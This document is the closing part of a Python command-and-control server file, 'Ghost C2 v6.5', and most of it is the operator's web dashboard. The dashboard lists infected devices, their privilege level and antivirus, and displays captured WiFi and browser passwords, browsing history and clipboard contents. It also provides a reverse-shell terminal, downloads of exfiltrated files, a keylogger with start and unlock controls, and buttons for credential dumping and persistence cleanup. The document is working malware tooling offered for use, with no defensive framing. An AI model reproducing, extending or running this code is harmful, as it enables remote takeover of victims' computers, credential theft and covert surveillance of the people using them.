.info-grid { display:grid; grid-template-columns:repeat(auto-fill,minmax(250px,1fr)); gap:12px; }
.info-item { padding:10px 14px; background:var(--bg-1); border-radius:6px; border:1px solid var(--border); }
.info-label { font-size:11px; color:var(--text-dim); text-transform:uppercase; letter-spacing:.3px; margin-bottom:4px; }
.info-value { font-size:13px; color:var(--text-bright); font-family:var(--font-mono); word-break:break-all; }

/* Tables */
table { width:100%; border-collapse:collapse; }
th { text-align:left; padding:10px 20px; font-size:11px; color:var(--text-dim); text-transform:uppercase; letter-spacing:.3px; border-bottom:1px solid var(--border); background:var(--bg-1); }
td { padding:10px 20px; font-size:13px; border-bottom:1px solid var(--border); }
tr:last-child td { border-bottom:none; }
tr:hover { background:var(--bg-3); }
.clickable { cursor:pointer; }
.search-box { padding:12px 20px; border-bottom:1px solid var(--border); }
.search-box input { width:100%; background:var(--bg-1); border:1px solid var(--border); color:var(--text); padding:8px 14px; border-radius:6px; font-size:13px; outline:none; }
.search-box input:focus { border-color:var(--green); }
.password-cell { cursor:pointer; font-family:var(--font-mono); color:var(--yellow); }

/* Tree view */
.tree-host {
  border-bottom:1px solid var(--border);
}
.tree-host:last-child { border-bottom:none; }
.tree-toggle {
  padding:12px 20px; cursor:pointer; display:flex; align-items:center; gap:10px;
  transition:background .1s; user-select:none;
}
.tree-toggle:hover { background:var(--bg-3); }
.tree-arrow { color:var(--text-dim); font-size:10px; transition:transform .15s; font-family:var(--font-mono); width:14px; }
.tree-arrow.open { transform:rotate(90deg); }
.tree-host-name { font-weight:600; color:var(--text-bright); font-size:13px; }
.tree-host-count { font-size:11px; color:var(--text-dim); margin-left:auto; font-family:var(--font-mono); }
.tree-body { display:none; background:var(--bg-1); }
.tree-body.open { display:block; }

/* Shell terminal */
.terminal { background:var(--bg-1); border:1px solid var(--border); border-radius:8px; overflow:hidden; display:flex; flex-direction:column; height:calc(100vh - 200px); }
.terminal-header { padding:8px 14px; background:var(--bg-2); border-bottom:1px solid var(--border); display:flex; align-items:center; gap:6px; }
.terminal-dot { width:10px; height:10px; border-radius:50%; }
.terminal-dot.r { background:#ff5f57; }
.terminal-dot.y { background:#febc2e; }
.terminal-dot.g { background:#28c840; }
.terminal-output { flex:1; overflow-y:auto; padding:14px; font-family:var(--font-mono); font-size:12px; line-height:1.6; }
.terminal-output .cmd { color:var(--green); }
.terminal-output .out { color:var(--text); white-space:pre-wrap; word-break:break-all; }
.terminal-output .sys { color:var(--text-dim); font-style:italic; }
.terminal-input { padding:10px 14px; border-top:1px solid var(--border); display:flex; align-items:center; gap:8px; background:var(--bg-2); }
.terminal-input .prompt { color:var(--green); font-family:var(--font-mono); font-size:13px; font-weight:700; }
.terminal-input input { flex:1; background:transparent; border:none; color:var(--text-bright); font-family:var(--font-mono); font-size:13px; outline:none; }
.status-online { color:var(--green); }
.status-offline { color:var(--text-dim); }

/* Cookie CSS removed in v6.3 — ABE-v20 */

/* Loot bar */
.loot-bar { background:var(--bg-1); height:6px; border-radius:3px; overflow:hidden; }
.loot-fill { height:100%; border-radius:3px; transition:width .3s; }

/* Files table */
.file-dl { color:var(--cyan); cursor:pointer; text-decoration:none; font-size:12px; }
.file-dl:hover { text-decoration:underline; }

/* Empty state */
.empty-state { text-align:center; padding:60px 24px; color:var(--text-dim); }
.empty-state .icon { font-size:36px; margin-bottom:12px; color:var(--border-light); }
.empty-state p { font-size:14px; }

/* Responsive */
@media (max-width: 768px) {
  body { flex-direction:column; }
  .sidebar {
    position:fixed; top:0; left:-260px; width:260px; height:100vh;
    z-index:100; transition:left .25s ease;
  }
  .sidebar.open { left:0; }
  .sidebar-overlay {
    display:none; position:fixed; top:0; left:0; width:100%; height:100%;
    background:rgba(0,0,0,.6); z-index:99;
  }
  .sidebar-overlay.open { display:block; }
  .hamburger { display:block; }
  .main { width:100%; }
  .content { padding:14px; }
  .topbar { padding:10px 14px; }
  .stats-grid { grid-template-columns:repeat(auto-fill,minmax(130px,1fr)); gap:10px; }
  .stat-value { font-size:22px; }
  .info-grid { grid-template-columns:1fr; }
  .terminal { height:calc(100vh - 160px); }
  /* cookie mobile CSS removed v6.3 */
  table { font-size:12px; }
  th, td { padding:8px 10px; }
}
@media (max-width: 480px) {
  .stats-grid { grid-template-columns:1fr 1fr; }
  .stat-card { padding:12px; }
  .panel-header { padding:10px 14px; flex-wrap:wrap; gap:6px; }
  .device-card { flex-wrap:wrap; padding:12px 14px; }
}
</style>
</head>
<body>

<div class="sidebar-overlay" id="sidebar-overlay" onclick="toggleSidebar()"></div>
<div class="sidebar" id="sidebar">
  <div class="logo"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="22" height="22" style="vertical-align:middle;margin-right:8px"><path d="M12 2C7.58 2 4 5.58 4 10v10.5c0 .83.67 1.5 1.5 1.5s1.08-.39 1.35-.85c.28-.46.84-.65 1.3-.65s1.02.19 1.3.65c.27.46.78.85 1.35.85h2.4c.57 0 1.08-.39 1.35-.85.28-.46.84-.65 1.3-.65s1.02.19 1.3.65c.27.46.78.85 1.35.85s1.5-.67 1.5-1.5V10c0-4.42-3.58-8-8-8zm-2.5 10a1.5 1.5 0 110-3 1.5 1.5 0 010 3zm5 0a1.5 1.5 0 110-3 1.5 1.5 0 010 3z"/></svg>Ghost - C2</div>
  <div class="nav">
    <a class="nav-item active" id="nav-overview" onclick="showPage('overview');closeSidebar()">
      <span class="dot g"></span><span>Overview</span></a>
    <a class="nav-item" id="nav-devices" onclick="showPage('devices');closeSidebar()">
      <span class="dot c"></span><span>Devices</span></a>
    <a class="nav-item" id="nav-wifi" onclick="showPage('wifi');closeSidebar()">
      <span class="dot p"></span><span>WiFi Keys</span></a>
    <!-- Cookies nav removed v6.3 (ABE-v20) -->
    <a class="nav-item" id="nav-shell" onclick="showPage('shell');closeSidebar()">
      <span class="dot g"></span><span>Shell</span></a>
    <a class="nav-item" id="nav-loot" onclick="showPage('loot');closeSidebar()">
      <span class="dot y"></span><span>Loot</span></a>
    <a class="nav-item" id="nav-files" onclick="showPage('files');closeSidebar()">
      <span class="dot r"></span><span>Files</span></a>
    <a class="nav-item" id="nav-keylog" onclick="showPage('keylog');closeSidebar()">
      <span class="dot o"></span><span>Keylogger</span></a>
  </div>
  <div class="nav-footer" id="panel-status">
    <span class="status-dot online" id="status-dot"></span>
    <span id="status-text">Online</span>
  </div>
  <a class="logout-btn" href="/logout">Logout</a>
</div>

<div class="main">
  <div class="topbar">
    <div style="display:flex;align-items:center;gap:10px">
      <button class="hamburger" onclick="toggleSidebar()">&#9776;</button>
      <span id="page-title">Overview</span>
    </div>
    <div class="meta" id="topbar-meta">
      <span class="status-dot online" id="topbar-status-dot" style="vertical-align:middle;margin-right:4px"></span>
      <span id="topbar-status-text">Online</span>
    </div>
  </div>
  <div class="content" id="content">
    <div class="empty-state"><div class="icon">...</div>Loading...</div>
  </div>
</div>

<script>
const DK = '{{ dk }}';
const API = '/api/c2';
let currentPage = 'overview';
let shellDeviceId = null;
let shellOutputIndex = 0;
let shellPollInterval = null;
let pageRefreshInterval = null;

// Auto-refresh for overview/devices pages (v6.5)
function startPageRefresh() {
  if (pageRefreshInterval) clearInterval(pageRefreshInterval);
  pageRefreshInterval = setInterval(() => {
    if (currentPage === 'overview') loadOverview();
    else if (currentPage === 'devices') loadDevices();
    else if (currentPage === 'files') loadFiles();
  }, 10000);
}
startPageRefresh();

// Status indicator (replaces clock)
async function checkStatus() {
  try {
    const r = await fetch('/health');
    const on = r.ok;
    document.querySelectorAll('.status-dot').forEach(d => d.className = 'status-dot ' + (on?'online':'offline'));
    const t = on ? 'Online' : 'Offline';
    const el1 = document.getElementById('status-text');
    const el2 = document.getElementById('topbar-status-text');
    if(el1) el1.textContent = t;
    if(el2) el2.textContent = t;
  } catch(e) {
    document.querySelectorAll('.status-dot').forEach(d => d.className = 'status-dot offline');
    const el1 = document.getElementById('status-text');
    const el2 = document.getElementById('topbar-status-text');
    if(el1) el1.textContent = 'Offline';
    if(el2) el2.textContent = 'Offline';
  }
}
checkStatus();
setInterval(checkStatus, 15000);

// Mobile sidebar
function toggleSidebar() {
  document.getElementById('sidebar').classList.toggle('open');
  document.getElementById('sidebar-overlay').classList.toggle('open');
}
function closeSidebar() {
  document.getElementById('sidebar').classList.remove('open');
  document.getElementById('sidebar-overlay').classList.remove('open');
}

// API
async function api(path) {
  const r = await fetch(`${API}${path}${path.includes('?')?'&':'?'}k=${DK}`, {credentials:'same-origin'});
  return r.json();
}
async function apiPost(path, body) {
  const r = await fetch(`${API}${path}?k=${DK}`, {
    method:'POST', headers:{'Content-Type':'application/json'},
    body: JSON.stringify(body), credentials:'same-origin'
  });
  return r.json();
}

// Navigation
function showPage(page) {
  currentPage = page;
  document.querySelectorAll('.nav-item').forEach(n => n.classList.remove('active'));
  document.getElementById('nav-'+page)?.classList.add('active');
  if (shellPollInterval) { clearInterval(shellPollInterval); shellPollInterval=null; }
  const loaders = {
    overview: loadOverview, devices: loadDevices, wifi: loadWifi,
    shell: loadShell, loot: loadLoot, files: loadFiles,
    keylog: loadKeylog,
  };
  (loaders[page] || loadOverview)();
}

// === OVERVIEW ===
async function loadOverview() {
  document.getElementById('page-title').textContent = 'Overview';
  const [stats, devices] = await Promise.all([api('/stats'), api('/devices')]);

  let html = `
    <div class="stats-grid">
      <div class="stat-card green"><div class="stat-label">Devices</div>
        <div class="stat-value green">${stats.devices}</div></div>
      <div class="stat-card orange"><div class="stat-label">Saved Passwords</div>
        <div class="stat-value orange">${stats.total_passwords || 0}</div></div>
      <div class="stat-card purple"><div class="stat-label">WiFi Networks</div>
        <div class="stat-value purple">${stats.wifi_networks}</div></div>
      <div class="stat-card yellow"><div class="stat-label">WiFi w/ Password</div>
        <div class="stat-value yellow">${stats.wifi_with_pass}</div></div>
      <div class="stat-card ${stats.shells_active>0?'green':'red'}">
        <div class="stat-label">Active Shells</div>
        <div class="stat-value ${stats.shells_active>0?'green':'red'}">${stats.shells_active}</div></div>
    </div>`;

  html += `<div class="panel"><div class="panel-header"><h3>Connected Devices</h3>
    <span class="badge">${devices.length}</span></div>`;
  if (devices.length === 0) {
    html += `<div class="empty-state"><p>Waiting for devices...</p></div>`;
  } else {
    for (const d of devices) {
      html += `
      <div class="device-card" onclick="showPage('devices')">
        <div class="device-status ${d.shell_active?'on':'off'}"></div>
        <div class="device-info">
          <div class="device-name">${esc(d.hostname)}</div>
          <div class="device-meta">${esc(d.username)}@${esc(d.local_ip)} · ${esc(d.platform)}</div>
          <div class="device-badges">
            ${d.is_elevated ? '<span class="badge-sm badge-red">ELEVATED</span>' : d.is_admin ? '<span class="badge-sm badge-orange">ADMIN (UAC)</span>' : '<span class="badge-sm badge-dim">LOCAL</span>'}
            <span class="badge-sm badge-purple">${d.wifi_count} wifi</span>
            <span class="badge-sm badge-orange">${d.total_passwords || 0} passwords</span>
            ${d.shell_active ? '<span class="badge-sm badge-green">SHELL ACTIVE</span>' : ''}
            ${d.keylog_active ? '<span class="badge-sm badge-orange">KEYLOG ON</span>' : ''}
            ${d.antivirus?.length ? '<span class="badge-sm badge-red">AV: '+esc(d.antivirus.join(', '))+'</span>' : ''}
          </div>
        </div>
      </div>`;
    }
  }
  html += `</div>`;
  document.getElementById('content').innerHTML = html;
}

// === DEVICES ===
async function loadDevices() {
  document.getElementById('page-title').textContent = 'Devices';
  const devices = await api('/devices');
  let html = '';
  for (const d of devices) {
    const isAdmin = d.is_admin;
    const isElevated = d.is_elevated;
    const privBadge = isAdmin
      ? (isElevated
         ? '<span class="badge" style="background:var(--red);color:#fff;margin-left:8px">ELEVATED</span>'
         : '<span class="badge" style="background:var(--orange);color:#000;margin-left:8px">ADMIN (UAC)</span>')
      : '<span class="badge" style="background:var(--bg-3);color:var(--text-dim);margin-left:8px">LOCAL</span>';
    html += `
    <div class="panel" style="margin-bottom:20px">
      <div class="panel-header">
        <h3><span class="device-status ${d.shell_active?'on':'off'}" style="display:inline-block;vertical-align:middle;margin-right:8px"></span>${esc(d.hostname)}${privBadge}</h3>
        <span class="badge">${d.shell_active?'ONLINE':'OFFLINE'}</span>
      </div>
      <div style="padding:20px">
        <div class="info-grid">
          <div class="info-item"><div class="info-label">Hostname</div><div class="info-value">${esc(d.hostname)}</div></div>
          <div class="info-item"><div class="info-label">Username</div><div class="info-value">${esc(d.username)}</div></div>
          <div class="info-item"><div class="info-label">Privilege</div><div class="info-value" style="color:${isElevated?'var(--red)':isAdmin?'var(--orange)':'var(--text-dim)'}">${isElevated?'Administrator (Elevated)':isAdmin?'Administrator (UAC)':'Standard User'}</div></div>
          <div class="info-item"><div class="info-label">Platform</div><div class="info-value">${esc(d.platform)}</div></div>
          <div class="info-item"><div class="info-label">Architecture</div><div class="info-value">${esc(d.arch)}</div></div>
          <div class="info-item"><div class="info-label">Local IP</div><div class="info-value">${esc(d.local_ip)}</div></div>
          <div class="info-item"><div class="info-label">External IP</div><div class="info-value">${esc(d.external_ip)}</div></div>
          <div class="info-item"><div class="info-label">MAC Address</div><div class="info-value">${esc(d.mac)}</div></div>
          <div class="info-item"><div class="info-label">Antivirus</div><div class="info-value" style="color:var(--red)">${esc((d.antivirus||[]).join(', ')||'None detected')}</div></div>
          <div class="info-item"><div class="info-label">Keylogger</div><div class="info-value" style="color:${d.keylog_active?'var(--orange)':'var(--text-dim)'}">${d.keylog_active?'Active ('+d.keylog_count+' entries)':'Inactive'}</div></div>
          <div class="info-item"><div class="info-label">First Seen</div><div class="info-value">${esc(d.first_seen?.substring(0,19)||'?')}</div></div>
          <div class="info-item"><div class="info-label">Saved Passwords</div><div class="info-value" style="color:var(--orange)">${d.total_passwords || 0}</div></div>
          <div class="info-item"><div class="info-label">WiFi Networks</div><div class="info-value" style="color:var(--purple)">${d.wifi_count}</div></div>
        </div>
        <div style="margin-top:16px;display:flex;gap:8px;flex-wrap:wrap">
          ${isElevated ? `<button onclick="sendCmd('${esc(d.hostname)}','dump_creds')" class="btn-action" title="Dump SAM/SYSTEM hives (elevated)">Dump Credentials</button>` : ''}
          <button onclick="sendCmd('${esc(d.hostname)}','keylog start')" class="btn-action btn-orange">Start Keylogger</button>
          <button onclick="sendCmd('${esc(d.hostname)}','keylog stop')" class="btn-action btn-dim">Stop Keylogger</button>
          <button onclick="if(confirm('Remove persistence from ${esc(d.hostname)}?'))sendCmd('${esc(d.hostname)}','cleanup')" class="btn-action btn-red">Cleanup</button>
        </div>
      </div>
    </div>`;
  }
  if (!devices.length) html = `<div class="empty-state"><p>No devices connected</p></div>`;
  document.getElementById('content').innerHTML = html;
}

async function sendCmd(deviceId, cmd) {
  await fetch(API + '/command', {
    method: 'POST', headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({device_id: deviceId, command: cmd})
  });
  alert('Command queued: ' + cmd);
}

// === WIFI (tree by host) ===
async function loadWifi() {
  document.getElementById('page-title').textContent = 'WiFi Credentials';
  const devices = await api('/devices');

  let html = `<div class="panel">
    <div class="panel-header"><h3>Captured WiFi Networks</h3>
      <span class="badge">${devices.reduce((s,d)=>s+d.wifi_count,0)}</span></div>
    <div class="search-box"><input type="text" placeholder="Search networks..." oninput="filterTree(this)"></div>`;

  if (devices.length === 0) {
    html += `<div class="empty-state"><p>No WiFi data yet</p></div>`;
  } else {
    for (const d of devices) {
      const nets = d.wifi_networks || [];
      if (nets.length === 0) continue;
      const hostId = 'wifi-' + esc(d.id).replace(/[^a-zA-Z0-9]/g,'_');
      html += `<div class="tree-host" data-searchable>
        <div class="tree-toggle" onclick="toggleTree('${hostId}')">
          <span class="tree-arrow" id="arrow-${hostId}">&#9654;</span>
          <span class="device-status ${d.shell_active?'on':'off'}"></span>
          <span class="tree-host-name">${esc(d.hostname)}</span>
          <span class="tree-host-count">${nets.length} networks</span>
        </div>
        <div class="tree-body" id="body-${hostId}">
          <table>
            <thead><tr><th>SSID</th><th>Password</th><th>Auth</th></tr></thead>
            <tbody>`;
      for (const n of nets) {
        const pw = n.password || '';
        html += `<tr data-searchable>
          <td style="color:var(--cyan);font-family:var(--font-mono);font-size:12px">${esc(n.ssid||'?')}</td>
          <td>${pw ? `<span class="password-cell" onclick="togglePw(this)" data-pw="${esc(pw)}" title="Click to reveal">--------</span>` : '<span style="color:var(--text-dim)">Open / No password</span>'}</td>
          <td style="font-size:11px;color:var(--text-dim)">${esc(n.auth||'')}</td>
        </tr>`;
      }
      html += `</tbody></table></div></div>`;
    }
  }
  html += `</div>`;
  document.getElementById('content').innerHTML = html;
}

// === COOKIES (tree by host) ===
// Cookies page removed in v6.3 — ABE-v20 renders all cookie values useless.

// === SHELL ===
async function loadShell() {
  document.getElementById('page-title').textContent = 'Reverse Shell';
  const devices = await api('/devices');
  const activeDevice = devices.find(d => d.shell_active) || devices[0];
  shellDeviceId = activeDevice?.id || null;
  shellOutputIndex = 0;

  let deviceSelect = '';
  for (const d of devices) {
    const sel = d.id === shellDeviceId ? 'selected' : '';
    deviceSelect += `<option value="${esc(d.id)}" ${sel}>${esc(d.hostname)} (${d.shell_active?'online':'offline'})</option>`;
  }

  let html = `
    <div style="margin-bottom:14px;display:flex;align-items:center;gap:12px">
      <label style="font-size:13px;color:var(--text-dim)">Target:</label>
      <select onchange="switchShellDevice(this.value)" style="background:var(--bg-2);border:1px solid var(--border);color:var(--text);padding:6px 12px;border-radius:6px;font-family:var(--font-mono);font-size:13px">
        ${deviceSelect}
        ${devices.length===0?'<option>No devices</option>':''}
      </select>
      <span id="shell-status" class="${activeDevice?.shell_active?'status-online':'status-offline'}">
        ${activeDevice?.shell_active?'Connected':'Disconnected'}
      </span>
    </div>
    <div class="terminal">
      <div class="terminal-header">
        <span class="terminal-dot r"></span>
        <span class="terminal-dot y"></span>
        <span class="terminal-dot g"></span>
        <span style="margin-left:8px;color:var(--text-dim);font-family:var(--font-mono);font-size:12px">PS@${esc(shellDeviceId||'none')}</span>
      </div>
      <div class="terminal-output" id="terminal-output">
        <div class="sys">[ Reverse Shell ]</div>
        <div class="sys">[ Waiting for beacon from target... ]</div>
      </div>
      <div class="terminal-input">
        <span class="prompt">PS&gt;</span>
        <input type="text" id="shell-input" placeholder="Type command..."
          onkeydown="if(event.key==='Enter')sendCommand()" ${!shellDeviceId?'disabled':''}>
      </div>
    </div>`;

  document.getElementById('content').innerHTML = html;
  if (shellDeviceId) {
    pollShell();
    shellPollInterval = setInterval(pollShell, 2000);
  }
}

function switchShellDevice(deviceId) {
  shellDeviceId = deviceId;
  shellOutputIndex = 0;
  document.getElementById('terminal-output').innerHTML = `
    <div class="sys">[ Switched to ${esc(deviceId)} ]</div>
    <div class="sys">[ Waiting for beacon... ]</div>`;
  document.getElementById('shell-input').disabled = false;
  if (shellPollInterval) clearInterval(shellPollInterval);
  pollShell();
  shellPollInterval = setInterval(pollShell, 2000);
}

async function pollShell() {
  if (!shellDeviceId) return;
  try {
    const data = await api(`/shell/output?device_id=${encodeURIComponent(shellDeviceId)}&since=${shellOutputIndex}`);
    const output = document.getElementById('terminal-output');
    for (const line of (data.output||[])) {
      const div = document.createElement('div');
      div.className = line.is_command ? 'cmd' : 'out';
      div.textContent = line.text;
      output.appendChild(div);
    }
    if (data.output?.length) {
      shellOutputIndex = data.total;
      output.scrollTop = output.scrollHeight;
    }
    const statusEl = document.getElementById('shell-status');
    if (statusEl) {
      statusEl.className = data.connected ? 'status-online' : 'status-offline';
      statusEl.textContent = data.connected ? 'Connected' : 'Disconnected';
    }
  } catch(e) {}
}

async function sendCommand() {
  const input = document.getElementById('shell-input');
  const cmd = input.value.trim();
  if (!cmd || !shellDeviceId) return;
  input.value = '';
  await apiPost('/command', { device_id: shellDeviceId, command: cmd });
}

// === LOOT (tree by host with passwords/history/bookmarks) ===
async function loadLoot() {
  document.getElementById('page-title').textContent = 'Loot';
  const [devices, loot] = await Promise.all([api('/devices'), api('/loot')]);

  let html = `
    <div class="stats-grid">
      <div class="stat-card green"><div class="stat-label">Devices</div>
        <div class="stat-value green">${loot.devices}</div></div>
      <div class="stat-card orange"><div class="stat-label">Saved Passwords</div>
        <div class="stat-value orange">${loot.total_passwords || 0}</div></div>
      <div class="stat-card purple"><div class="stat-label">WiFi Cracked</div>
        <div class="stat-value purple">${loot.wifi_with_passwords} / ${loot.total_wifi}</div></div>
    </div>`;

  // Per-device loot tree
  for (const d of devices) {
    const hostId = 'loot-' + d.id.replace(/[^a-zA-Z0-9]/g,'_');
    const pwCount = d.passwords_count || 0;
    const histCount = d.history_count || 0;
    const bkCount = d.bookmarks_count || 0;

    html += `<div class="panel" style="margin-bottom:16px">
      <div class="tree-toggle" onclick="toggleTree('${hostId}')" style="padding:14px 20px">
        <span class="tree-arrow" id="arrow-${hostId}">&#9654;</span>
        <span class="device-status ${d.shell_active?'on':'off'}"></span>
        <span class="tree-host-name">${esc(d.hostname)}</span>
        <span style="margin-left:auto;display:flex;gap:6px">
          <span class="badge-sm badge-cyan">${pwCount} passwords</span>
          <span class="badge-sm badge-purple">${histCount} history</span>
          <span class="badge-sm badge-orange">${bkCount} bookmarks</span>
        </span>
      </div>
      <div class="tree-body" id="body-${hostId}">`;

    // Passwords
    if (d.passwords && d.passwords.length > 0) {
      html += `<div style="padding:12px 20px;border-bottom:1px solid var(--border)">
        <h4 style="font-size:12px;color:var(--text-dim);margin-bottom:8px;text-transform:uppercase;letter-spacing:.3px">Saved Passwords</h4>
        <table><thead><tr><th>URL</th><th>Username</th><th>Password</th></tr></thead><tbody>`;
      for (const pw of d.passwords) {
        html += `<tr>
          <td style="font-size:11px;max-width:300px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap"><a href="${esc(pw.url||'')}" target="_blank" style="color:var(--cyan)">${esc(pw.url||'?')}</a></td>
          <td style="font-family:var(--font-mono);font-size:12px;color:var(--text-bright)">${esc(pw.username||'')}</td>
          <td>${pw.password && pw.password !== '[ABE-v20]' && pw.password !== '[no-key]' ? `<span class="password-cell" onclick="togglePw(this)" data-pw="${esc(pw.password)}">--------</span>` : '<span style="color:var(--text-dim)">encrypted (ABE-v20)</span>'}</td>
        </tr>`;
      }
      html += `</tbody></table></div>`;
    }

    // History
    if (d.history && d.history.length > 0) {
      html += `<div style="padding:12px 20px;border-bottom:1px solid var(--border)">
        <h4 style="font-size:12px;color:var(--text-dim);margin-bottom:8px;text-transform:uppercase;letter-spacing:.3px">Browser History (last ${d.history.length})</h4>
        <div style="max-height:300px;overflow-y:auto">`;
      for (const h of d.history.slice(0, 50)) {
        html += `<div style="padding:4px 0;font-size:11px;border-bottom:1px solid var(--border)">
          <a href="${esc(h.url||'')}" target="_blank" style="color:var(--cyan)">${esc(h.title||h.url||'?')}</a>
          <span style="color:var(--text-dim);margin-left:8px;font-family:var(--font-mono)">${esc(h.visits||'')} visits</span>
        </div>`;
      }
      html += `</div></div>`;
    }

    // Clipboard
    if (d.clipboard) {
      html += `<div style="padding:12px 20px;border-bottom:1px solid var(--border)">
        <h4 style="font-size:12px;color:var(--text-dim);margin-bottom:8px;text-transform:uppercase;letter-spacing:.3px">Clipboard Content</h4>
        <pre style="background:var(--bg-0);padding:10px;border-radius:4px;font-size:11px;color:var(--text);white-space:pre-wrap;word-break:break-all">${esc(d.clipboard)}</pre>
      </div>`;
    }

    html += `</div></div>`;
  }

  // Top Domains by Cookie Count removed in v6.3 (ABE-v20)
  document.getElementById('content').innerHTML = html;
}

// === FILES (tree by device) ===
async function loadFiles() {
  document.getElementById('page-title').textContent = 'Exfiltrated Files';
  const files = await api('/files');

  // Group by device
  const byDevice = {};
  for (const f of files) {
    const dev = f.device_id || 'Unknown';
    if (!byDevice[dev]) byDevice[dev] = [];
    byDevice[dev].push(f);
  }

  let html = `<div class="panel">
    <div class="panel-header"><h3>Exfiltrated Files</h3>
      <span class="badge">${files.length}</span></div>`;

  if (files.length === 0) {
    html += `<div class="empty-state"><p>No files exfiltrated yet. Use "exfil &lt;path&gt;" in Shell.</p></div>`;
  } else {
    for (const dev of Object.keys(byDevice)) {
      const devFiles = byDevice[dev];
      const hostId = 'files-' + dev.replace(/[^a-zA-Z0-9]/g,'_');
      html += `<div class="tree-host">
        <div class="tree-toggle" onclick="toggleTree('${hostId}')">
          <span class="tree-arrow" id="arrow-${hostId}">&#9654;</span>
          <span class="tree-host-name">${esc(dev)}</span>
          <span class="tree-host-count">${devFiles.length} files</span>
        </div>
        <div class="tree-body" id="body-${hostId}">
          <table>
            <thead><tr><th>Filename</th><th>Size</th><th>Timestamp</th><th>Download</th></tr></thead>
            <tbody>`;
      for (const f of devFiles) {
        const sizeStr = f.size > 1048576 ? (f.size/1048576).toFixed(1)+' MB' : f.size > 1024 ? (f.size/1024).toFixed(1)+' KB' : f.size+' B';
        html += `<tr>
          <td style="font-family:var(--font-mono);color:var(--cyan);font-size:12px">${esc(f.filename)}</td>
          <td style="font-family:var(--font-mono);font-size:12px">${sizeStr}</td>
          <td style="font-family:var(--font-mono);font-size:11px;color:var(--text-dim)">${esc(f.timestamp?.substring(0,19)||'')}</td>
          <td><a class="file-dl" href="/api/c2/file/${esc(f.id)}?k=${DK}" target="_blank">Download</a></td>
        </tr>`;
      }
      html += `</tbody></table></div></div>`;
    }
  }
  html += `</div>`;
  document.getElementById('content').innerHTML = html;
}

// === KEYLOGGER ===
let keylogDeviceId = null;
let keylogPollInterval = null;

async function loadKeylog() {
  document.getElementById('page-title').textContent = 'Keylogger';
  if (keylogPollInterval) { clearInterval(keylogPollInterval); keylogPollInterval = null; }

  const devices = await api('/devices');

  let html = `<div class="panel">
    <div class="panel-header"><h3>Keylogger Control</h3></div>
    <div style="padding:16px">
      <select id="keylog-device" style="background:var(--bg-1);border:1px solid var(--border);color:var(--text);padding:8px 12px;border-radius:6px;font-size:13px;min-width:200px" onchange="keylogDeviceId=this.value;loadKeylogData()">
        <option value="">Select device...</option>`;
  for (const d of devices) {
    const sel = d.hostname === keylogDeviceId ? 'selected' : '';
    const admin = d.is_admin ? ' [ADMIN]' : '';
    const kl = d.keylog_active ? ' (logging)' : '';
    html += `<option value="${esc(d.hostname)}" ${sel}>${esc(d.hostname)}${admin}${kl}</option>`;
  }
  html += `</select>
      <div style="display:inline-flex;gap:8px;margin-left:12px">
        <button class="btn-action btn-orange" onclick="sendKeylogCmd('keylog start')">Start</button>
        <button class="btn-action" onclick="sendKeylogCmd('keylog unlock 90')">Unlock Monitor (90s)</button>
        <button class="btn-action btn-dim" onclick="sendKeylogCmd('keylog stop')">Stop</button>
        <button class="btn-action btn-red" onclick="clearKeylog()">Clear Log</button>
      </div>
    </div>
  </div>
  <div class="panel" style="margin-top:16px">
    <div class="panel-header"><h3>Captured Keystrokes</h3>
      <span class="badge" id="keylog-count">0</span></div>
    <div id="keylog-output" style="padding:16px;font-family:var(--font-mono);font-size:12px;min-height:300px;max-height:600px;overflow-y:auto;background:var(--bg-0);white-space:pre-wrap;line-height:1.6;color:var(--text)">
      <span style="color:var(--text-dim)">Select a device to view keylog data...</span>
    </div>
  </div>`;

  document.getElementById('content').innerHTML = html;

  if (keylogDeviceId) loadKeylogData();
  keylogPollInterval = setInterval(() => { if (keylogDeviceId) loadKeylogData(); }, 3000);
}

async function loadKeylogData() {
  if (!keylogDeviceId) return;
  const entries = await api('/keylog/' + encodeURIComponent(keylogDeviceId));
  const countEl = document.getElementById('keylog-count');
  if (countEl) countEl.textContent = entries.length;

  const el = document.getElementById('keylog-output');
  if (!el) return;

  if (!entries.length) {
    el.innerHTML = '<span style="color:var(--text-dim)">No keystrokes captured yet. Start the keylogger or wait for unlock trigger.</span>';
    return;
  }

  let html = '';
  for (const e of entries) {
    if (e.t === 'win') {
      html += `\n<span style="color:var(--cyan)">--- [${esc(e.ts)}] ${esc(e.v)} ---</span>\n`;
    } else {
      const v = e.v;
      if (v.startsWith('[') && v.endsWith(']')) {
        html += `<span style="color:var(--orange)">${esc(v)}</span>`;
      } else {
        html += esc(v);
      }
    }
  }
  el.innerHTML = html;
  el.scrollTop = el.scrollHeight;
}

async function sendKeylogCmd(cmd) {
  if (!keylogDeviceId) { alert('Select a device first'); return; }
  await fetch(API + '/command', {
    method: 'POST', headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({device_id: keylogDeviceId, command: cmd})
  });
}

async function clearKeylog() {
  if (!keylogDeviceId) { alert('Select a device first'); return; }
  await fetch(API + '/keylog/' + encodeURIComponent(keylogDeviceId) + '/clear', { method: 'POST' });
  loadKeylogData();
}

// === HELPERS ===
function esc(s) {
  if (s == null) return '';
  const d = document.createElement('div');
  d.textContent = String(s);
  return d.innerHTML;
}

function togglePw(el) {
  if (el.classList.contains('revealed')) {
    el.textContent = '--------';
    el.classList.remove('revealed');
  } else {
    el.textContent = el.dataset.pw;
    el.classList.add('revealed');
  }
}

function toggleTree(id) {
  const body = document.getElementById('body-'+id);
  const arrow = document.getElementById('arrow-'+id);
  if (body && arrow) {
    body.classList.toggle('open');
    arrow.classList.toggle('open');
  }
}

function filterTree(input) {
  const filter = input.value.toLowerCase();
  document.querySelectorAll('.tree-host').forEach(host => {
    const text = host.textContent.toLowerCase();
    host.style.display = text.includes(filter) ? '' : 'none';
  });
}

// filterCookies removed v6.3

// Auto-refresh overview every 10s
setInterval(() => { if (currentPage === 'overview') loadOverview(); }, 10000);

// Initial load
loadOverview();
</script>
</body>
</html>
''';


# Inicializacao / Main
if __name__ == "__main__":
    DATA_DIR.mkdir(parents=True, exist_ok=True)
    SHELL_DIR.mkdir(parents=True, exist_ok=True)
    FILES_DIR.mkdir(parents=True, exist_ok=True)

    print("=" * 50)
    print("  Ghost C2 - Server v6.5")
    print("=" * 50)
    print(f"  Port:       {PORT}")
    print(f"  Data dir:   {DATA_DIR}")
    print(f"  API key:    {API_KEY[:4]}...{API_KEY[-4:]}")
